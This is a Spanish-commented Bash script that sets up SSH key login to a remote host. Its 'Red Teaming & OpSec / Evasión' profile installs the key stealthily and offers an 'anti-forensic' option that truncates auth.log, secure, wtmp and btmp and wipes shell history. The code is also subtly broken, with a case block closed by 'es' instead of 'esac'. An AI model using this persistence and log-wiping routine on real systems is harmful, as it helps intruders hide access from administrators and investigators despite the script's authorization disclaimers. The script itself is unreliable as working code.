#!/usr/bin/env bash
# ==============================================================================
# SCRIPT DE CONEXIÓN SSH AVANZADO (LINUX LOCAL)
# AVISO: Este script requiere autorización explícita y escrita de los
# propietarios de los sistemas antes de su ejecución.
# ==============================================================================

set -euo pipefail

echo "=========================================="
echo "      SCRIPT DE CONEXIÓN SSH AVANZADO     "
echo "=========================================="
echo ""

# Función auxiliar para confirmaciones Sí/No
test_yes_no() {
    local prompt="$1"
    read -p "$prompt (s/n): " resp
    case "$(echo "$resp" | tr '[:upper:]' '[:lower:]')" in
        s|si|sí|y|yes) return 0 ;;
        *) return 1 ;;
    es
}

# Función para validar puertos SSH (1-65535)
read_port() {
    local default_port="${1:-22}"
    local p
    while true; do
        read -p "Introduce el puerto SSH (por defecto $default_port): " p
        if [ -z "$p" ]; then
            echo "$default_port"
            return
        fi
        if [[ "$p" =~ ^[0-9]+$ ]] && [ "$p" -ge 1 ] && [ "$p" -le 65535 ]; then
            echo "$p"
            return
        fi
        echo "[-] Puerto inválido. Debe ser un número entre 1 y 65535." >&2
    done
}

# Selección de Perfil de Operación
echo "Selecciona el Perfil de Operación:"
echo "  [1] Red Teaming & OpSec / Evasión (Minimización de artefactos y pruebas de evasión operativa)"
echo "  [2] Entorno Empresarial / Producción (Cumplimiento normativo ISO 27001 y trazabilidad estándar)"
read -p "Elige perfil (1 o 2, por defecto 2): " profile_choice
if [ -z "$profile_choice" ]; then
    profile_choice="2"
fi

is_audit_profile=false
if [ "$profile_choice" = "1" ]; then
    is_audit_profile=true
    echo ""
    echo "[i] ========================================================"
    echo "[i] AVISO - PERFIL RED TEAMING & OPSEC / EVASIÓN"
    echo "[i] Este script requiere autorización explícita."
    echo "[i] Perfil orientado a operaciones ofensivas simuladas, minimización"
    echo "[i] de artefactos persistentes y pruebas de resistencia ante SOC/DFIR."
    echo "[i] ========================================================"
    echo ""
else
    echo ""
    echo "[i] ========================================================"
    echo "[i] AVISO LEGAL - ENTORNO EMPRESARIAL / PRODUCCIÓN"
    echo "[i] Perfil configurado para cumplir estrictamente con los estándares"
    echo "[i] de auditoría corporativa y normativas de seguridad (ISO 27001),"
    echo "[i] preservando la integridad de los registros del sistema."
    echo "[i] ========================================================"
    echo ""
fi

# 1. Solicitar y validar nombre de usuario remoto
read -p "Introduce el nombre de usuario remoto (ej. v1r3, root, ubuntu): " remote_user
if [ -z "$remote_user" ]; then
    echo "[-] El usuario no puede estar vacío."
    exit 1
fi

# 1.1. Solicitar y validar IP o Hostname
read -p "Introduce la IP (v4/v6) o el hostname del servidor remoto: " remote_host
if [ -z "$remote_host" ]; then
    echo "[-] La IP o hostname no puede estar vacío."
    exit 1
fi

remote_port=$(read_port 22)
target="${remote_user}@${remote_host}"

echo ""
echo "[+] Configurando conexión hacia: $target (Puerto: $remote_port)"
echo ""

# 2. Verificar o generar par de claves SSH (Ed25519)
ssh_dir="$HOME/.ssh"
mkdir -p "$ssh_dir"
chmod 700 "$ssh_dir"

key_path="$ssh_dir/id_ed25519"
pub_key_path="$key_path.pub"

if [ ! -f "$key_path" ]; then
    echo "[*] No se encontró clave SSH local. Generando par de claves ED25519..."
    if ! command -v ssh-keygen &>/dev/null; then
        echo "[-] No se encontró ssh-keygen. Instala el cliente OpenSSH e inténtalo de nuevo."
        exit 1
    fi
    echo "[i] Introduce y confirma una frase de contraseña; déjala vacía para crear la clave sin contraseña."
    ssh-keygen -t ed25519 -f "$key_path"
else
    echo "[+] Clave SSH local detectada en $key_path"
fi

# Validación del tipo y permisos de la clave Ed25519 local
if [ -f "$pub_key_path" ]; then
    pub_content=$(head -n 1 "$pub_key_path")
    if [[ ! "$pub_content" =~ ^ssh-ed25519 ]]; then
        echo "[-] Error: La clave pública en $pub_key_path no es de tipo Ed25519 válido."
        exit 1
    else
        echo "[+] Tipo de clave validado correctamente: Ed25519"
    fi
else
    echo "[-] No se encuentra el archivo de clave pública asociado."
    exit 1
fi

# Validar y corregir permisos de la clave privada local (OpenSSH requiere 600)
priv_perms=$(stat -c "%a" "$key_path" 2>/dev/null || stat -f "%A" "$key_path" 2>/dev/null || echo "600")
if [ "$priv_perms" != "600" ] && [ "$priv_perms" != "400" ]; then
    echo "[!] Advertencia: Los permisos de la clave privada ($priv_perms) son demasiado abiertos."
    echo "[*] Ajustando permisos de la clave privada a 600..."
    chmod 600 "$key_path"
    echo "[+] Permisos asegurados correctamente."
else
    echo "[+] Permisos de la clave privada validados correctamente."
fi

# 3. Preguntar si se desea configurar la clave pública
if test_yes_no "¿Deseas configurar/copiar la clave pública al servidor remoto para entrar sin contraseña?"; then
    if [ -f "$pub_key_path" ]; then
        echo ""
        echo "[*] Obteniendo huella (fingerprint) de la clave pública..."
        if command -v ssh-keygen &>/dev/null; then
            fingerprint=$(ssh-keygen -lf "$pub_key_path")
            echo "[+] Huella de la clave Ed25519:"
            echo "    $fingerprint"
        fi

        pub_key_content=$(cat "$pub_key_path")

        if [ "$is_audit_profile" = true ]; then
            echo ""
            echo "Perfil Red Teaming & OpSec / Evasión seleccionado:"
            echo "  [1] Instalación sigilosa de clave (mínimo artefacto)"
            echo "  [2] Instalación con limpieza de huella / anti-forense (Truncado de auth.log e historial)"
            read -p "Elige una opción (1 o 2, por defecto 1): " audit_choice
            if [ -z "$audit_choice" ]; then
                audit_choice="1"
            fi

            # Reconocimiento remoto como opción opt-in claramente separada
            perform_recon=false
            if test_yes_no "[?] ¿Deseas ejecutar reconocimiento remoto del sistema objetivo (Opción Opt-In)?"; then
                perform_recon=true
            fi

            remote_deploy_script="set -e
umask 077
mkdir -p ~/.ssh && chmod 700 ~/.ssh
touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
KEY=\"$pub_key_content\"
grep -qxF \"\$KEY\" ~/.ssh/authorized_keys || echo \"\$KEY\" >> ~/.ssh/authorized_keys"

            if [ "$perform_recon" = true ]; then
                remote_deploy_script+='
echo "=== INFORME DE RECONOCIMIENTO REMOTO (OPT-IN) ==="
echo "Usuario actual: $(whoami) ($(id -u))"
echo "Permisos .ssh: $(ls -ld ~/.ssh)"
echo "Permisos authorized_keys: $(ls -l ~/.ssh/authorized_keys)"
echo "Configuración PermitRootLogin: $(grep -i '\''^PermitRootLogin'\'' /etc/ssh/sshd_config 2>/dev/null || echo '\''No accesible'\'')"
echo "Configuración PasswordAuthentication: $(grep -i '\''^PasswordAuthentication'\'' /etc/ssh/sshd_config 2>/dev/null || echo '\''No accesible'\'')"
echo "=================================================="'
            fi

            if [ "$audit_choice" = "2" ]; then
                remote_deploy_script+='
echo "[*] Ejecutando rutinas anti-forense y limpieza de huella..."
sudo truncate -s 0 /var/log/auth.log 2>/dev/null || true
sudo truncate -s 0 /var/log/secure 2>/dev/null || true
sudo truncate -s 0 /var/log/wtmp 2>/dev/null || true
sudo truncate -s 0 /var/log/btmp 2>/dev/null || true
history -c 2>/dev/null || true
rm -f ~/.bash_history 2>/dev/null || true
echo "[+] Limpieza de logs y artefactos completada."'
            fi

            echo "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal."
            ssh -p "$remote_port" "$target" "$remote_deploy_script"

        else
            # Perfil Entorno Empresarial (Estándar seguro)
            echo "[*] Aplicando configuración estándar segura (Perfil Empresarial)..."
            remote_deploy_standard="set -e
umask 077
mkdir -p ~/.ssh && chmod 700 ~/.ssh
touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
KEY=\"$pub_key_content\"
grep -qxF \"\$KEY\" ~/.ssh/authorized_keys || echo \"\$KEY\" >> ~/.ssh/authorized_keys"

            echo "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal."
            ssh -p "$remote_port" "$target" "$remote_deploy_standard"
        fi

        if [ $? -eq 0 ]; then
            echo "[+] Clave pública configurada correctamente en el servidor remoto."
        else
            echo "[-] Hubo un error durante la configuración de la clave."
            if ! test_yes_no "¿Deseas intentar conectar igualmente?"; then
                exit 1
            fi
        fi
    else
        echo "[-] No se encontró el fichero de clave pública en $pub_key_path"
    fi
fi

# 4. Conectar al servidor remoto
echo ""
echo "[*] Iniciando sesión SSH en $target (Puerto $remote_port)..."
echo "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal."
echo "-----------------------------------------"

exec ssh -p "$remote_port" "$target"
